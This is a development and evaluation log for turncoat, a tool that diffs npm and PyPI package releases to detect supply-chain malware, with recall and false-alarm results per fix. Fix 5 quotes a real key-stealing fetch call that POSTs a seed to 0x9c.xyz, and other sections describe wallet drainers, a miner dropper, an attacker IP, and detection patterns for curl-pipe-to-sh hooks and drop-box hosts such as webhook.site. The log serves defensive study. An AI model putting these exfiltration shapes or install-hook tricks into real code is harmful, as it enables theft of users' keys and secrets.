# Milestones and verification log

Each milestone lists what "done" means and the evidence that showed it. Every push runs CI:
`cargo fmt --check`, `clippy -D warnings` and all tests on Linux and Windows, plus the
real-registry regression suite (see below).

## Standing checks

| Check | Where | Guards against |
|-------|-------|----------------|
| Unit + fixture tests (inert hand-made packages) | `cargo test` | logic regressions |
| CLI tests (exit codes, output formats, bad input) | `crates/turncoat-cli/tests` | broken UX |
| **Quiet**: 30 real popular-package bumps stay below their allowed severity | `eval/benign-npm.txt`, `regression_npm.rs` | noise creeping in |
| **Visible**: esbuild's install-time network/exec and axios's runtime-chosen transport are still seen | `regression_npm.rs` | the analyzer going blind |
| Live fetch: download, sha512 verify, unpack, then offline from cache | `fetch.rs` (ignored test) | registry/cache breakage |
| **Quiet (PyPI)**: 32 real releases of popular projects stay below MEDIUM, including the two first-run false alarms | `eval/benign-pypi.txt`, `regression_pypi.rs` | noise creeping in |
| **Visible (PyPI)**: PyYAML 6.0.2's in-tree build backend is still seen | `regression_pypi.rs` | the analyzer going blind |
| **PyPI new dependencies**: the quiet set runs with them on; coverage's `.pth` is MEDIUM, a missing name HIGH | `regression_pypi.rs` | dependency noise, or blindness |
| **PEP 740**: sampleproject's attestation is seen added, and dropped when diffed backwards | `regression_pypi.rs` | integrity API breakage |
| Real requirements file: altered digest HIGH, update diffed, new package inspected | `cli.rs` (ignored test) | Python lockfile breakage |

The regression suite was itself checked: removing the one documented exception
(TypeScript 7) makes it fail with the exact package, file, line and rule.

## M0: local diff engine (done 2026-12-16)

- Workspace, core model, JS analyzer (network, process, dynamic code), npm install hooks and
  implicit `binding.gyp` build, terminal + JSON output.
- Evidence: 6 inert fixtures produce exactly the expected findings; 5 real package bumps
  (axios, esbuild, chalk, express, lodash) produce no findings; lodash (1,054 files) in 0.72 s.
- Gap found and carried to M1: axios chooses `http`/`https` through a variable, which M0
  missed.

## M1: real packages from the registry (done 2026-12-16)

| Step | Done when | Evidence |
|------|-----------|----------|
| Alias tracking | axios's `transport = isHttps ? https : http` is seen | regression test `axios_runtime_transport_is_visible` |
| Evidence at use sites | findings point at the call, not the `require` line | fixture test (`setup.js:5`, not `:3`) |
| `curl ... \| sh` in hooks | flagged as process execution | unit tests incl. `\|\|` not being a pipe |
| Import-graph reachability | install tier flows through `require` chains; chain shown | `deep-install-chain` fixture: byte-identical file flagged because a new hook now reaches it |
| Registry fetch | sha512-verified download, in-memory unpack, cache, `--offline` | unit tests incl. path traversal and symlink entries proven present then skipped; live test |
| Package details diff | new deps (incl. optional/peer), publisher change, provenance dropped | unit tests; exit-code rule fixed (it used to skip "removed" findings, which would have hidden a dropped provenance) |
| Markdown output | PR-comment-ready table + evidence | CLI test |

Real-world noise check: latest stable bump of 30 popular packages, including native and
install-script packages (sharp, puppeteer, bcrypt, sqlite3, esbuild, @swc/core, node-gyp).
First run: 3 HIGH findings. Each was judged:

| Package | Finding | Verdict | Action |
|---------|---------|---------|--------|
| typescript 6.0.3 -> 7.0.2 | import-time code now spawns a process | true positive (TS 7 native rewrite) | kept; documented exception |
| uuid 14.0.2 -> 14.0.3 | `prepare` script changed | false positive: `prepare` never runs for registry installs | `prepare` is now git-only (T2, LOW) |
| bcrypt 5.1.1 -> 6.0.0 | `install` changed to `node-gyp-build` | real but routine | exact standard build-helper commands are MEDIUM; anything else stays HIGH |

After fixes: 29/30 below HIGH, the 30th is the documented true positive. Warm-cache diffs take
30-470 ms.

Known limits carried forward:

- New dependencies are reported, but their own code is not analyzed yet (lockfile mode, M3,
  will diff every changed package).
- Name-based binding tracking ignores shadowing; object-property aliases
  (`const t = { a: https }`) are not followed.
- No typosquat check on new dependency names yet.

## M2: malware recall (in progress)

Harness: `eval/` (Docker only; samples never leave an offline, read-only, non-root container).
Corpus: all 1,448 hijacked npm releases in DataDog's dataset; 1,373 have a clean earlier
version to diff against (43 have none, 32 are gone from the registry).

Before running, the sample probe exposed a hole: JS files over 8 MiB were silently not
analyzed, and real payloads sit right there (10-12 MB). Fixed: cap raised to 32 MiB, anything
larger is reported as "too large to analyze" at its tier, and files over 64 MiB no longer fail
the package. A unit test for it caught a second bug (hooks pointing at an oversized file lost
their install tier).

### Baseline run, 2026-12-16 (turncoat at commit 5a70244)

| | Detected |
|---|---|
| HIGH or above (default `--fail-on`) | **1,125 / 1,373 (81.9%)** |
| MEDIUM or above | 1,332 / 1,373 (97.0%) |
| Mean per discovery date (45 waves) | 72.0% at HIGH |

Misses at HIGH, by cause (248):

| Samples | Wave | Cause | Planned fix |
|---|---|---|---|
| 117 | 2026-06-17 (`@mastra/*`) | payload lives in a new registry dependency, `easy-day-js` (a `dayjs` look-alike) | **fixed**, see Fix 4 |
| 60 | 2026-05-11 (`@tanstack/*`) | new optional dependency from a **GitHub commit**; git deps run their build script on install | **fixed**, see Fix 1 |
| 18 | 2025-09-14 (Shai-Hulud 1) | hook spelled `postInstall`. **Tested: npm 10.9 and yarn 1.22 don't run it** (exact names only; pnpm 11 runs no dependency scripts unapproved), so the payload never runs on install. Not a real miss | explained, see Fix 3 |
| 18 | 2025-09-08/09 (chalk/debug, duckdb) | obfuscated browser wallet drainer that *wraps* `fetch`/`XMLHttpRequest` instead of calling them: zero findings | **fixed**, see Fix 2 (1 left: see below) |
| 17 | 2025-06-07 (gluestack) | obfuscated RAT: module names are computed, so no capability is visible | **fixed**, see Fix 2 |
| 18 | various | not yet examined | |

### Fix 1: dependencies that skip the registry

Dependency specs are classified the way npm reads them (registry range, `npm:` alias, git,
tarball URL, local path). New: a new git/URL dependency is HIGH, a registry dependency moved to
git/URL is HIGH, and a dependency re-pointed to a different package through an alias is HIGH.

| | Before | After |
|---|---|---|
| HIGH or above | 1,125 (81.9%) | **1,192 (86.8%)** |
| MEDIUM or above | 1,332 (97.0%) | 1,332 (97.0%) |

- Gained 67 (60 from 2026-05-11, 7 from the neighboring 2026-05-12/19 waves), all through
  `npm.dependency.added-unregistered`. Lost 0. No other sample changed severity.
- False-alarm check: the 30 benign bumps stay quiet; of 993 distinct *clean* baseline versions
  only 2 ship any git dependency at all, so a release *adding* one is rare.

### Fix 2: code that newly hides what it does

New capability `code.obfuscated`, scored by tier like the others, from two signals chosen by
measuring the missed samples:

- **obfuscator-generated names**: 20+ distinct `_0x1a2b`-style identifiers (javascript-obfuscator's
  default). The chalk/debug drainer has 314, node-ipc 1,035; minifiers never emit them.
- **code pushed out of view**: a statement that starts after 200+ spaces with code before it on
  the same line (gluestack: 630-794 spaces). Statement starts come from the parser, so
  whitespace in strings, templates or comments never counts. A unit test caught the first
  version flagging deep indentation.

| | Before | After |
|---|---|---|
| HIGH or above | 1,192 (86.8%) | **1,228 (89.4%)** |
| MEDIUM or above | 1,332 (97.0%) | 1,369 (99.7%) |

- Gained 36 (gluestack 17+1, chalk/debug 14, duckdb 3, node-ipc 1). Lost 0.
- Also fires on 631 samples already caught another way (all of Shai-Hulud 2.0, among
  others): a second, independent signal.
- False-alarm check: the 30 benign bumps stay quiet. Diffing all 993 clean baselines *from an
  empty package* (every file new): the padding signal matches none; the name signal matches 2
  (`@nx/key`, `@nx/enterprise-cloud`, Nx's deliberately obfuscated license packages, which are
  obfuscated in every release and so stay quiet on updates).
- Left: `@coveops/abi` (MEDIUM). The obfuscated payload is found, but in a browser build that
  bundlers load through `module`/`browser`, which turncoat doesn't treat as entry points yet.

### Fix 3: lookalike hooks and more entry points

- `npm.hook-lookalike.added` (MEDIUM): a script named like an install hook with different
  letter case. Verified with a harmless local package that writes a marker file per spelling:
  only lowercase `postinstall` ran under npm 10.9.8 and yarn 1.22.22. MEDIUM, not HIGH,
  because the script does not run; it shows intent.
- `module`, `browser` (string or file map), `unpkg` and `jsdelivr` now count as import-time
  entry points, as bundlers and CDNs load them.

| | Before | After |
|---|---|---|
| HIGH or above | 1,228 (89.4%) | 1,228 (89.4%) |
| MEDIUM or above | 1,369 (99.7%) | **1,371 (99.9%)** |

As predicted, HIGH did not move: the `postInstall` payloads do not run on install, and
`@coveops/abi`'s payload is a CDN loader that a page links by URL (no manifest field names it).
Lookalike fired on all 24 `postInstall` samples of that wave. Lost 0; 30 benign bumps quiet.

Excluding the 18 samples whose payload cannot run on install, HIGH detection is
1,228 / 1,355 (90.6%).

### Fix 4: look inside new dependencies

When a release adds a registry dependency, turncoat now resolves the version npm would install
(npm-pick-manifest's rules: dist-tag, else `latest` if it satisfies, else the highest match,
non-deprecated first; ranges via `nodejs-semver`), downloads it with the same hash check and
limits, and reports what its install hooks run, one level deep. Decided severities:

- a new dependency's install script is HIGH; a standard native-build helper (`node-gyp-build`,
  `prebuild-install`, a `binding.gyp`, ...) is MEDIUM;
- what that install code does is capped at HIGH: the dependency arrives with this behavior
  rather than changing, so CRITICAL stays for a package's own code turning;
- `npm.dependency.taken-down` (HIGH): every version of the new dependency is npm's
  `0.0.1-security` placeholder, i.e. npm removed it as malware. Live today this is what the
  axios 1.14.1 diff shows for `plain-crypto-js`;
- a dependency that can't be fetched or resolved is LOW with the reason, never a failed diff;
  at most 25 new dependencies per diff (`--no-new-deps` turns the check off).

npm has removed both malicious dependencies, so the eval serves them from a mirror on the
offline container's loopback: the real version lists, plus the dataset's own copies
(`samples/npm/malicious_intent`, decrypted in memory) in place of the placeholders. The
takedown rule therefore never fires in the eval; detection comes from the code.

| | Before | After |
|---|---|---|
| HIGH or above | 1,228 (89.4%) | **1,346 (98.0%)** |
| MEDIUM or above | 1,371 (99.9%) | 1,371 (99.9%) |

- Gained 118: all 117 of the Mastra wave (`easy-day-js@1.11.22`: postinstall, obfuscated
  install code, request to `23.254.164.92`) and axios 1.14.1 (`plain-crypto-js@4.2.1`:
  postinstall). Lost 0; no other sample changed severity. 257 samples add some dependency.
- Version choice matters: `easy-day-js@1.11.21`, published a day earlier, is a clean copy of
  dayjs with no install script. Resolution picks 1.11.22 because the range is `^1.11.21`.
- False-alarm check: on the 30 benign bumps the check adds nothing. typescript 7 adds 20
  platform packages, vite and bcrypt one each; all were downloaded and none has an install
  script. A release adding a package like esbuild (downloads a binary on install) is HIGH by
  design: that is the same mechanism an attacker uses, and worth a look before upgrading.

Excluding the 18 samples whose payload cannot run on install, HIGH detection was
1,346 / 1,355 (99.3%) after this fix.

### Fix 5: data sent to a hardcoded host

xrpl 4.2.1-4.2.4 and `@solana/web3.js` 1.95.7 steal keys from code that already made network
requests, so only a new host mention (MEDIUM) showed. All five add the same shape:
`fetch("https://0x9c.xyz/xc", {method: 'POST', headers: {'ad-referral': seed}})`; solana splits
bs58-encoded key bytes across fake `x-amz-cf-*` headers to `sol-rpc.xyz`.

New capability `net.send`, keyed by host and scored by tier like the others: a network call
(`fetch`, `navigator.sendBeacon`, `http(s).request/get`, HTTP clients, transpiled
`(0, x.default)(...)`) whose URL is a literal starting with a hardcoded host, and which carries
data from the program: an argument that isn't a literal or a callback, or an expression inside
the URL. A host the old version already sent to is not new. Matching on key-related names was
considered and rejected: solana's function takes `process`, not `secretKey`.

| | Before | After |
|---|---|---|
| HIGH or above | 1,346 (98.0%) | **1,351 (98.4%)** |
| MEDIUM or above | 1,371 (99.9%) | 1,371 (99.9%) |

- Gained exactly the 5 targets. Lost 0; no other sample changed severity. `net.send` also fires
  at HIGH on 29 samples already caught another way.
- False-alarm check, now at scale (see below): `net.send` fired on 1 of 904 clean updates
  (`kwami` 1.5.8 adding an ElevenLabs API client), which a new `fetch` already flagged, so it
  adds no alarmed update. 30 benign bumps: no `net.send` at all.

Excluding the 18 samples whose payload cannot run on install, HIGH detection is
1,351 / 1,355 (99.7%). Left at HIGH: `@coveops/abi` (CDN loader), `mgc` (baseline is a
placeholder), `@rxap/ngx-bootstrap` x2 (not yet examined).

### False alarms at scale

New harness phase `benign`: each distinct clean baseline diffed against the clean version
before it, from the registry (new-dependency inspection on, separate cache, no sample opened).
904 real updates of the same packages the attacks targeted.

- **13 / 904 (1.4%) flagged at HIGH**, all rules together, as of fix 5 (12 after the fix below). Several are worth a
  look by design (provenance dropped twice, a changed install script, new `child_process` use).
- Precision bug found and fixed: `tcsp-test-vd` reported `axios.on` / `axios.features` as
  requests. Its bundle is minified (`var d = require("axios")`, and unrelated objects elsewhere
  are also named `d`), and any property of an HTTP-client module counted. Now only request
  methods (`get`, `post`, `request`, ...) and client factories (`create`, `extend`,
  `defaults`) count. Re-run: malware set unchanged (0 severity changes, 1,351 at HIGH); clean
  updates **12 / 904 (1.3%)** at HIGH, only `tcsp-test-vd` and `axios-builder` changed.
- Scope-aware bindings (follow-up): names now resolve through oxc's semantic analysis, so a
  module binding applies only to uses of that exact declaration (a minified `d.get(...)` on an
  unrelated `d` is no longer `axios.get`). Built-in names (`fetch`, `eval`, `WebSocket`, ...)
  still count when declared locally, unless that declaration holds a module: minifiers never
  produce those names, and a first version that skipped local `fetch` lost 27 findings in
  `bun`'s installer and opened an evasion route (`function fetch(u, o) {...}`). `require`,
  `window`, `global` and `globalThis` stay name-based (CommonJS/UMD wrappers pass them in as
  parameters); `self` counts only as the real global (`var self = this`).
  Re-run: 0 severity changes on either set (1,351 at HIGH; 12/904 clean updates); nothing
  removed; 11 MEDIUM findings added in samples already caught, because baselines that call
  `node-fetch` are no longer mistaken for global `fetch` (checked by hand on
  `@asyncapi/generator` 2.8.4). Cost: about +20% on large packages (typescript 6->7: 868 ms
  to 1,040 ms), nothing measurable on small ones. Declared minimum Rust corrected from 1.88 to
  1.98, which every oxc 0.163 crate already required.

### The last misses (outside the 18 install-time lookalikes)

- **Baseline rule fixed in the eval.** It used to take the highest earlier version, which for 68
  samples was a prerelease of the same release (`1.2.3-alpha.0` for `1.2.3`) and for 5 was npm's
  `0.0.1-security` takedown placeholder. Users on `^` ranges never sit on a prerelease, and a
  placeholder is an empty package, not a clean release. Now a stable sample is compared with the
  previous stable release; placeholders never count. 117 baselines changed; verdicts changed only
  for the 5 placeholder cases (4 `mgc`, `@vietmoney/react-big-calendar`), which have no clean
  earlier version and are now skipped. Result: **1,347 / 1,368 (98.5%) at HIGH**. The clean-update
  check uses the same rule, so its pairs changed too: prerelease-to-release pairs that are nearly
  the same build (`0.2.1-alpha.0 -> 0.2.1`) became real stable updates (`0.2.0 -> 0.2.1`), and
  false alarms went from 12 / 904 to **16 / 902 (1.8%)**: 6 such pairs now HIGH (new network calls,
  `new Function`, a provenance drop in feature releases), 2 prerelease pairs gone. No pair present
  in both runs changed severity.
- `@rxap/ngx-bootstrap` 19.0.3 and 19.0.4: nothing to find in the samples. 19.0.3 against 19.0.2
  is a version bump with no code change; the 19.0.4 sample does not contain the package's code
  (`fesm2022/rxap-ngx-bootstrap.mjs` is missing). Left as misses; not tuned for.
- `@coveops/abi` 2.0.1: a browser crypto-wallet drainer (wallet addresses, `eth_sendTransaction`,
  XHR hooks) appended to two Stencil bundles under `dist/abi/`. The declared entries
  (`dist/index.cjs.js`, `dist/index.js`) do not exist, so nothing reaches it on import and it is
  call-time code, reported as MEDIUM obfuscation at the right file. **Decided: newly obfuscated
  code is HIGH at every tier** (it was MEDIUM at call time). Legitimate updates almost never start
  shipping obfuscator output, and browser payloads often sit in bundles no entry point reaches.
  Re-run: malware **1,348 / 1,368 (98.5%) at HIGH**, the only change being `@coveops/abi`; clean
  updates unchanged at 16 / 902 (0 obfuscation findings). Trade-off accepted: a package that
  starts shipping obfuscated code on purpose (some commercial SDKs) now fails at the default
  `--fail-on high`; packages obfuscated in every release stay quiet, since only additions count.

## M3: lockfile mode, SARIF, GitHub Action (done 2026-12-17)

### Lockfile mode

`turncoat lock old.json new.json`, or `turncoat lock --base <ref> [package-lock.json]` (old
side read with `git show`). npm `package-lock.json` v2/v3; v1 (npm 6) is refused with a message.

- Pairing: a package can be installed at several versions at once, so each new version of a
  name is paired with a version that went away, at the same install path first, then the
  closest lower version. A further copy of a package that stays installed is compared with the
  closest version already there.
- Updated packages get the full diff (new dependencies are not fetched separately: the lockfile
  lists the exact versions it installs, and those show up as added packages). Added packages
  get the install-time check new dependencies get. Removed packages are listed. Bundled
  dependencies, workspace folders and links are skipped.
- Lockfile checks (HIGH): `integrity` that disagrees with the registry's for the same digest
  algorithm (`lockfile.integrity.mismatch`); the same version with a different `integrity`
  than before (`lockfile.integrity.changed`); a pinned version the registry no longer serves,
  or a package npm took down (`lockfile.package.missing`). git/URL/file sources are listed as
  not inspected (LOW).
- Packages are inspected in parallel (`--jobs`, default 8); cache writes got per-call temp
  names so threads can't collide.
- Tests: unit tests for parsing and pairing; offline CLI tests for the pair form, `--base`
  against a real git repo, JSON and Markdown, and bad arguments; a real-registry regression
  test (clean update, tampered integrity, new package with an install script, a package npm
  took down).
- Real lockfile: axios's own `package-lock.json`, v1.7.0 to v1.8.0: 36 changed packages in 4 s
  (cold cache). Caught one false alarm before commit: npm rewrites old `sha1-` integrity entries
  as `sha512-` for the same contents, which a string comparison read as new contents; integrity
  values are now compared per algorithm.
- Found while testing: `ws` 8.2.3 to 8.17.1 was HIGH because it switched from `https.get` to
  `https.request`. Behaviors were keyed by exact API, so swapping one function of a module for
  another read as new.

### Same-module swaps are not new behavior

A network, process or dynamic-code call through a module the package already used for that
capability, at the same or a more automatic tier, is now an INFO `behavior.changed` note
("Now calls https.request where the old version called https.get") instead of an addition.
Reusing the exact old function was already silent, so this opens no new route. Global names
(`fetch`, `eval`), hosts, and computed access (`cp[name]`) still match exactly.

- Re-run: malware unchanged at **1,348 / 1,368 at HIGH**; one sample moved CRITICAL to HIGH
  (`@asyncapi/cli` 4.1.3, still caught by its new `preinstall` hook). 157 findings became
  notes: 149 call-time `child_process`/`http` swaps in samples caught by other findings, and 8
  install-time `child_process` swaps in 7 samples whose clean versions already ran processes
  from a `postinstall` script (`@asyncapi/cli`, `@automagik/genie`, `cmux-agent-mcp`; checked on
  the registry). Clean updates: **14 / 902 (1.6%)** at HIGH, from 16 (`napi-postinstall` and
  `@uipath/maestro-tool`, both `child_process` swaps). `ws` 8.2.3 to 8.17.1: INFO.

### SARIF output

`--format sarif` (SARIF 2.1.0) on both commands. Each finding is a result whose `level` follows
its severity (CRITICAL/HIGH error, MEDIUM warning, LOW/INFO note); each rule carries the highest
severity it reached in the run as `security-severity`, which code scanning ranks alerts by.
Lockfile results point at the line of the package's entry in the lockfile, so code scanning can
annotate the change itself; package diffs point at the file inside the package. Results carry a
stable fingerprint (FNV-1a of package, rule, message, file) so re-runs don't duplicate alerts.

- Checked against the official OASIS schema (`sarif-schema-2.1.0.json`) with `jsonschema`: the
  first output had 25 errors (a `contextRegion` with only a snippet; regions need a start line).
  Now 0 on four outputs: a package diff, the CLI fixture, a lockfile diff with every lockfile
  rule, and axios's real lockfile (63 results, 63 distinct fingerprints).
- Lockfile results keep the package's code snippet in `properties`, not as the lockfile line's
  context.

### GitHub Action

`action.yml` (composite) at the repo root: builds turncoat from the action's own source,
fetches the pull request's base commit, runs `turncoat lock --base`, writes the Markdown report
to the job summary and to one PR comment (found again by a hidden marker and updated in place),
optionally writes SARIF, and fails the check at `fail-on`. Skips when the lockfile did not
change.

Acceptance, on the private test repo `abdulwaarith0/turncoat-action-test`, PR #1:

- Bump chalk and add esbuild: check **failed** on esbuild's install script (7 HIGH findings),
  comment posted with the report (27 changed packages), SARIF written (7 results).
- Drop esbuild: check **passed**, the same comment updated to NO NEW BEHAVIOR (still one
  comment), SARIF with 0 results.
- Found and fixed: the build was never cached after a failing check, because `actions/cache`
  saves only when the job succeeds and the action fails the job exactly when it finds
  something. Restore and save are now separate steps. Verified from a cold cache: a failing run
  saved the build (3 min compile), the next run restored it and the whole job took 13 s.
- `hashFiles()` can't see files outside the workspace (the action's source), so the cache key
  is computed in a step.

## Prebuilt binaries (done 2026-12-17)

`.github/workflows/release.yml` runs on a `v<version>` tag (it refuses a tag that doesn't match
the workspace version): builds `turncoat` for x86_64 and aarch64 Linux (musl, static), aarch64
and x86_64 macOS and x86_64 Windows, runs each binary on its own platform (version, an offline
package diff and an offline lockfile diff, each expected to report findings), packages it with
LICENSE and README, and publishes a release with `SHA256SUMS`. Tags `v0.0.*` and tags with a
`-` are marked pre-release.

- First release: `v0.0.1` (pre-release), all five smoke tests passed. Checked again locally:
  checksums match; the Windows binary runs a diff; the Linux x86_64 binary runs on Alpine and on
  Debian (no musl loader present), so it is fully static.
- The action uses the release binary when pinned to a tag (`@v0.0.1`) and builds from source
  otherwise. Checked locally with a real tag (downloaded, checksum OK, binary ran) and a missing
  one (falls back). On the test repo, pinned to `@v0.0.1`: the release is not readable from
  another repository while turncoat is private, so it fell back to building, as designed; the
  download path takes effect once the repository is public.
- Fixed on the way: the source hash for the build cache used `sha256sum`, which macOS runners
  don't have.
- Cost while private: each release job takes about 7 minutes; with macOS billed at 10x and
  Windows at 2x, a release is about 190 of the 2,000 free monthly minutes. Public repositories
  are not billed.

## M4: PyPI (done 2026-12-17)

Acceptance: eval numbers for PyPI, covering `setup.py`, `.pth`, build backends and wheels vs
sdists. Results: `eval/results/RESULTS-pypi.md`.

### What was built

- A Python analyzer on Astral's `ruff_python_parser` (pure Rust, error-recovering, also reads
  Python 2): imports and aliases (`import subprocess as sp`, `run = os.system`,
  `__import__('os')`, `getattr(os, 'system')`), the same capabilities as npm, data sent to a
  hardcoded host, `exec`/`eval` of decoded data, PyArmor, whitespace padding.
- What runs on import: module-level code, class bodies, decorators and default values, plus
  module-level functions that load-time code calls or registers. Everything else in a
  function, lambdas and the `if __name__ == "__main__":` block run only on call (T2), and so
  do modules imported inside such functions.
- Entry points per kind of file. Wheel: `.pth` files and `sitecustomize`/`usercustomize` (T0,
  every Python start), top-level modules and packages, looking through namespace packages
  (T1). Sdist: `setup.py` and an in-tree build backend (T0), the packages it would install
  (T1).
- PyPI downloads from the JSON API, checked against PyPI's sha256, https only, cached.
  turncoat compares the same kind of file for both releases: a pure wheel when both have one,
  else the sdist, else a platform wheel; `#wheel` / `#sdist` force one. Archives (`.whl`,
  `.zip`, `.tar.gz`) and directories work too, and the ecosystem is detected from the files.
- PyPI rules: `pypi.pth.added` HIGH (LOW for setuptools' namespace boilerplate, recognized
  statement by statement), `pypi.sitecustomize.added` HIGH, `pypi.wheel.dropped` MEDIUM,
  `pypi.build-backend.in-tree` MEDIUM, dependency, build-requirement and direct-URL changes.
- New on both ecosystems: `file.executable.disguised` HIGH (PE, ELF or Mach-O behind a source or
  text name), `file.executable.added` MEDIUM (the first native executables in a package), and
  new references to request catchers, tunnels and paste sites (`webhook.site`, `*.oast.fun`,
  `ngrok`, ...) at HIGH at any tier.

### Eval

The dataset's `samples/pypi/compromised_lib` has 29 samples from 14 projects. 28 have a clean
earlier release on PyPI (nhmpy's project is gone). The top-500 run diffs the latest release of
each of the 500 most downloaded projects against the stable release before it.

| Run | Malware at HIGH+ | Clean updates at HIGH+ |
|-----|------------------|------------------------|
| After the recall fixes below | 25/28 (89.3%) | 2/489 |
| Final | **25/28 (89.3%)** | **0/489 (0.0%)** |

Misses in the first pass (which also had one error), and what fixed them:

- litellm 1.82.7 runs a base64-decoded script with `subprocess.run` at module level of
  `proxy/proxy_server.py`. It showed as INFO "moved" because the old release had
  `subprocess.run` elsewhere. That one was inside a function, so it ran on call, not on import.
  Fixed by the load-time model above: now HIGH at T1.
- mistralai 2.4.6 starts processes in `mistralai/client/__init__.py`. `mistralai/` has no
  `__init__.py` (a namespace package), so the file wasn't an import entry. Fixed: namespace
  directories are looked through; now HIGH at T1.
- num2words 0.5.15 and 0.5.16 ship `num2words/_build.py`, a 1.3 MB Windows executable with a
  Python name. Fixed by `file.executable.disguised`.
- ultralytics 8.3.45 runs `os.system` with a `webhook.site` URL in `ultralytics/__init__.py`.
  It was already MEDIUM; the drop-box host list makes it HIGH.
- embiggen 0.11.97: the baseline has no wheel, so forcing `#wheel` failed. The harness now lets
  turncoat match the sample's kind and fall back to what the baseline release has.

Still missed:

- ultralytics 8.3.41 and 8.3.42 (INFO): a new function `safe_run` makes a downloaded file
  executable and starts it with `subprocess.Popen`, pointing it at a mining pool. Nothing calls
  it on import, and the old release already used `subprocess.check_output`, so the
  same-module rule reports it as INFO `behavior.changed`. Caught since by `exec.dropped`
  (below).
- memoryos 2.0.34 (MEDIUM): new Go executables for six platforms (`file.executable.added`) and a
  new outbound request in a module nothing imports on load. Also caught by `exec.dropped`.

False alarms in the first top-500 run, both fixed:

- future 1.0.0: `setup(project_urls=...)` and `__copyright__ = '... (https://...)'` read as
  install-time hosts. Hosts in `setup()`'s `url`/`download_url`/`project_urls`/`home_page`
  keywords and in `__dunder__ = ...` assignments are metadata now.
  (`requests.get(url=...)` still counts.)
- google-cloud-aiplatform 2.13.0: setuptools writes the version into the name of its
  `-nspkg.pth` file, so it looked new on every release. `.pth` names are compared with the
  version masked, and setuptools' namespace boilerplate is LOW.

Not analyzed in the top-500 run: 9 projects with fewer than two stable releases, and torch and
pyspark, whose files exceed the 256 MiB download limit. turncoat now refuses those from the size
PyPI reports, without downloading them. Median diff time on the samples is 414 ms offline
(release build).

npm, rerun with the same binary: **1366/1368 (99.9%)** at HIGH, up from 1348. The 18 samples
that used a `postInstall` hook (with the capital I; it never runs) send to webhook.site from
`bundle.js`, which the drop-box host list now flags. Clean npm updates are unchanged at
14/902 (1.6%).

Checks added: fixture tests on four hand-made distributions (`tests/fixtures/pypi`: `.pth`
dropper, `setup.py` sending data, import-time vs call-time code, clean bump), CLI tests (PyPI
directories, mixing ecosystems, bad specs, empty offline cache), and the PyPI regression suite
in CI.

## PyPI follow-ups (done 2026-12-17)

### Starts a file it made executable (`exec.dropped`)

A new capability: a process call that starts a file the same function made executable. The
chmod forms it knows are `os.chmod`/`lchmod`/`fchmod` with an executable mode, `Path.chmod`,
`chmod +x`/`755` run as a command, and on npm `fs.chmod`/`fs.chmodSync` and shelljs's
`chmod('+x', p)`. The path is followed through plain assignments. It is HIGH even when only a
call runs it (T2), like hidden code, and the same-module rule doesn't soften it. Files that
never mention `chmod` skip the scan.

| | PyPI malware at HIGH+ | npm malware at HIGH+ | Clean PyPI / npm at HIGH+ |
|---|---|---|---|
| Before | 25/28 | 1366/1368 | 0/489, 14/902 |
| After | **28/28 (100%)** | 1366/1368 | 0/489, 14/902 |

ultralytics 8.3.41 and 8.3.42 (INFO before) and memoryos 2.0.34 (MEDIUM) are now HIGH. On npm,
105 samples gain the finding as extra evidence; no severity changes. No clean update in either
set produces it. Fixture: `tests/fixtures/pypi/dropper`.

The rule doubled the npm eval's median time (304 → 608 ms, confirmed by rerunning the M4 image
on the same machine: 301 ms). Most npm malware bundles mention `chmod`, so the scan ran on
nearly every sample, and it collected the names in every assignment of every function,
including whole modules a bundle wraps in functions. Now it walks only functions whose own text
contains `chmod` (a function without it can't hold one that does) and stops collecting names at
function boundaries. npm median back to **303 ms**, with no finding changed on any of the 1,368
samples, the 28 PyPI ones or the 1,805 first-release ones. create-hest-app 0.1.7 → 0.1.8 (an
831 KB bundle): 342 ms before, 195 ms after, 190 ms at M4 (best of 12 runs).

### New PyPI dependencies are inspected

Like npm (M2 Fix 4): for each requirement a release adds, turncoat picks the release pip would
install (PEP 440 through `pep440-rs`: the highest match, yanked only if nothing else matches,
pre-releases only if the specifier names one or nothing else matches), the file pip would
prefer (pure wheel, then platform wheel, then sdist), downloads it sha256-checked and reports
what it runs without being imported: `.pth` files, `sitecustomize`, an sdist's `setup.py`, and
what those reach. One level deep, at most 25 new dependencies.

The first pass was noisy: setuptools' `distutils-precedence.pth` reaches its whole import
graph (dozens of HIGH findings), and `.pth` files in coverage and pywin32 were HIGH. The fix is
the project's age, measured from the new release's upload day: a project first published less
than 90 days before (or of unknown age) keeps full severity up to HIGH; an established one is
MEDIUM at most, unless the finding is hidden code, data sent out, a dropped executable, a drop
box or a disguised executable. Plain host references are left out. A requirement PyPI has no
project for is HIGH (`pypi.dependency.missing`, the dependency-confusion signal).

Evidence: the PyPI regression suite now runs with dependency inspection on and still stays
quiet; a new visible check expects coverage 7.18.0's `.pth` at MEDIUM and a made-up name as
missing at HIGH. Clean top-500 rerun: still 0/489 at HIGH and 30 at MEDIUM, unchanged. Real
upgrades (black 22.12→23.1, pydantic 1.10→2.0, flask 2.2→2.3, jupyter-core 4→5) give no
dependency findings and take 2–5 s.

### Python lockfiles

`turncoat lock` reads `uv.lock`, `poetry.lock` (including the old `[metadata.files]` hashes)
and requirements files (`--hash`, markers, line continuations, `-e`, URL requirements). It
recognizes the format from the contents, so the same `--base` and GitHub Action work. Mixing an
npm lockfile with a Python one is refused with exit 2.

- Updated packages get the full diff between their two PyPI releases; new ones are checked as
  new dependencies (age counted from today).
- Pinned sha256 digests: a version whose digests changed between the two lockfiles is
  `lockfile.integrity.changed` HIGH. Files are compared by name when both sides name them;
  adding a digest is not a change. Digests PyPI doesn't serve for that release are
  `lockfile.integrity.mismatch` HIGH, and a pinned release PyPI doesn't have is
  `lockfile.package.missing` HIGH.
- Packages from git, URLs, paths or other indexes are listed (LOW, not inspected).

Evidence: unit tests for each format; an offline uv.lock pair covering an editable app, a git
dependency, a removal, a same-version digest change and a new package; a real
`requirements.txt` end to end (an altered certifi digest is HIGH, a requests update is diffed,
a new idna is inspected). Real lockfiles from GitHub with no changes made: pydantic's
`uv.lock` (3 updated, LOW, 2.9 s), python-poetry's `poetry.lock` (38 changed, LOW, 8 s),
pyca/cryptography's uv-compiled constraints file (3 changed, LOW, 5.4 s). None of them shows an
integrity finding.

### PEP 740 provenance

PyPI publishes the attestations it verified at upload on its integrity API, including the
trusted publisher (a GitHub or GitLab workflow, or a Google service account). turncoat reads it
for both compared files:

- `pypi.provenance.dropped` HIGH: the previous release was attested, this one wasn't. A stolen
  API token can upload but can't produce the CI's attestation.
- `pypi.publisher.changed` MEDIUM: a different repository or account attested it.
- `pypi.publisher.workflow-changed` LOW: same repository, another workflow or environment.
- `pypi.provenance.added` INFO.

